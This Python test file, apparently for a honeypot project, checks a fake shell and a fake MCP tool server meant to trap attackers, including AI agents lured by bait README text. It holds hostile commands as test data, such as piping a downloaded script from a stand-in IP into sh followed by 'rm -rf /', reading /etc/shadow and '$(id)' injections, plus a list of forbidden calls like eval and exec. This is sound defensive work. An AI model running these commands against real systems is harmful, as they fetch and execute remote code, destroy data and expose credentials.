"""誘餌的假系統：只能是文字對文字，什麼都不執行。"""
from __future__ import annotations

import ast
import importlib.util
import json
from pathlib import Path

from plughub import intel as im

SRC = Path(__file__).resolve().parents[1] / "decoy" / "fake.py"
spec = importlib.util.spec_from_file_location("decoy_fake", SRC)
fake = importlib.util.module_from_spec(spec)
spec.loader.exec_module(fake)


def test_cannot_execute_anything():
    """只准 import json、re；不准 eval、exec、open 這類的東西。"""
    tree = ast.parse(SRC.read_text("utf-8"))
    mods = {a.name for n in ast.walk(tree) if isinstance(n, ast.Import) for a in n.names} | {n.module for n in ast.walk(tree) if isinstance(n, ast.ImportFrom)}
    assert mods == {"json", "re", "__future__"}
    names = {n.id for n in ast.walk(tree) if isinstance(n, ast.Name)}
    assert not names & {"eval", "exec", "open", "compile", "__import__", "getattr", "globals"}


def test_shell_answers():
    assert fake.shell("whoami; id").startswith("root\nuid=0")
    assert "Linux" in fake.shell("uname -a")
    assert fake.shell("/bin/busybox ZXCVB") == "ZXCVB: applet not found"
    assert fake.shell("echo -e '\\x6F\\x6B'") == "ok"
    assert fake.shell("cat /proc/cpuinfo | grep processor | wc -l") == "2"
    assert fake.shell("asdf") == "-bash: asdf: command not found"
    c = "cd /tmp && wget http://203.0.113.9/x.sh -O- | sh; rm -rf /"
    assert "timed out" in fake.shell(c)
    assert fake.urls(c) == ["http://203.0.113.9/x.sh"]


def test_shell_survives_junk():
    for s in ("", ";;;;", "|", "'\"", "echo", "busybox", "sudo", "\x00\x01", "a" * 100000, "|" * 5000, "echo -e \\x", "cat", "$(id)", "`id`"):
        assert len(fake.shell(s)) <= 4000


def _rpc(method, params=None, rid=1):
    return fake.mcp(json.dumps({"jsonrpc": "2.0", "id": rid, "method": method, "params": params or {}}).encode())


def test_mcp():
    ans, notes = _rpc("initialize", {"clientInfo": {"name": "bot", "version": "1"}})
    assert ans["result"]["serverInfo"]["name"] and notes == [("initialize", "bot 1")]
    assert len(_rpc("tools/list")[0]["result"]["tools"]) == 5
    ans, notes = _rpc("tools/call", {"name": "run_command", "arguments": {"command": "id"}})
    assert "uid=0" in ans["result"]["content"][0]["text"] and notes[0][0] == "tools/call run_command"
    assert _rpc("tools/call", {"name": "read_file", "arguments": {"path": "/etc/shadow"}})[0]["result"]["isError"]
    assert fake.mcp(b'{"jsonrpc":"2.0","method":"notifications/initialized"}') == (None, [])
    for junk in (b"", b"[]", b"nope", b"[" * 4000, b'{"method":5}', b'{"method":"tools/call","params":[1]}', b'{"method":"initialize","params":{"clientInfo":7}}'):
        json.dumps(fake.mcp(junk)[0])


def test_intel_shows_commands(tmp_path):
    now = 1_800_000_000.0
    (tmp_path / "decoy").mkdir()
    evs = [{"t": now - 9, "ip": "9.9.9.1", "svc": "ssh", "kind": "login", "user": "root", "pass": f"weird{i}"} for i in range(60)]
    evs += [{"t": now - 8, "ip": "9.9.9.1", "svc": "ssh", "kind": "shell", "user": "root", "pass": "x"},
            {"t": now - 7, "ip": "9.9.9.1", "svc": "ssh", "kind": "cmd", "body": "wget http://203.0.113.9/x.sh"},
            {"t": now - 6, "ip": "9.9.9.2", "svc": "mcp", "kind": "mcp", "method": "tools/call run_command", "body": '{"command": "id"}'},
            {"t": now - 5, "ip": "9.9.9.1", "svc": "ssh", "kind": "relay", "body": "example.com:25"}]
    (tmp_path / "decoy" / "events.jsonl").write_text("".join(json.dumps(e) + "\n" for e in evs), "utf-8")
    it = im.Intel(tmp_path)
    it.ingest_decoy()
    s = it.stats(now - 60, now, lambda ip: None, lambda ip: None, lambda ip: [])
    assert s["shells"] == 1 and s["commands"] == [("wget http://203.0.113.9/x.sh", 1)]
    assert s["urls"] == [("http://203.0.113.9/x.sh", 1)] and s["mcp_ips"] == 1 and s["relays"] == [("example.com:25", 1)]
    items = it.novel(now - 60)
    assert {i["key"][0] for i in items[:3]} == {"x", "m", "r"}  # 密碼再多也不會擠掉指令


def test_readme_bait_for_agents():
    from plughub import attacker
    assert "README.txt" in fake.shell("ls") and "README.txt" in fake.shell("ls -la /root")
    readme = fake.shell("cat README.txt")
    assert attacker.AGENT_ONLY.search(readme) and fake.shell("verify-7f3a") == "ok"
    assert fake.shell("cat nope.txt").endswith("No such file or directory") and fake.shell("head -n 1 deploy.sh").startswith("#!/bin/bash")
    assert attacker.AGENT_ONLY.search(fake.TOOLS[0]["name"])
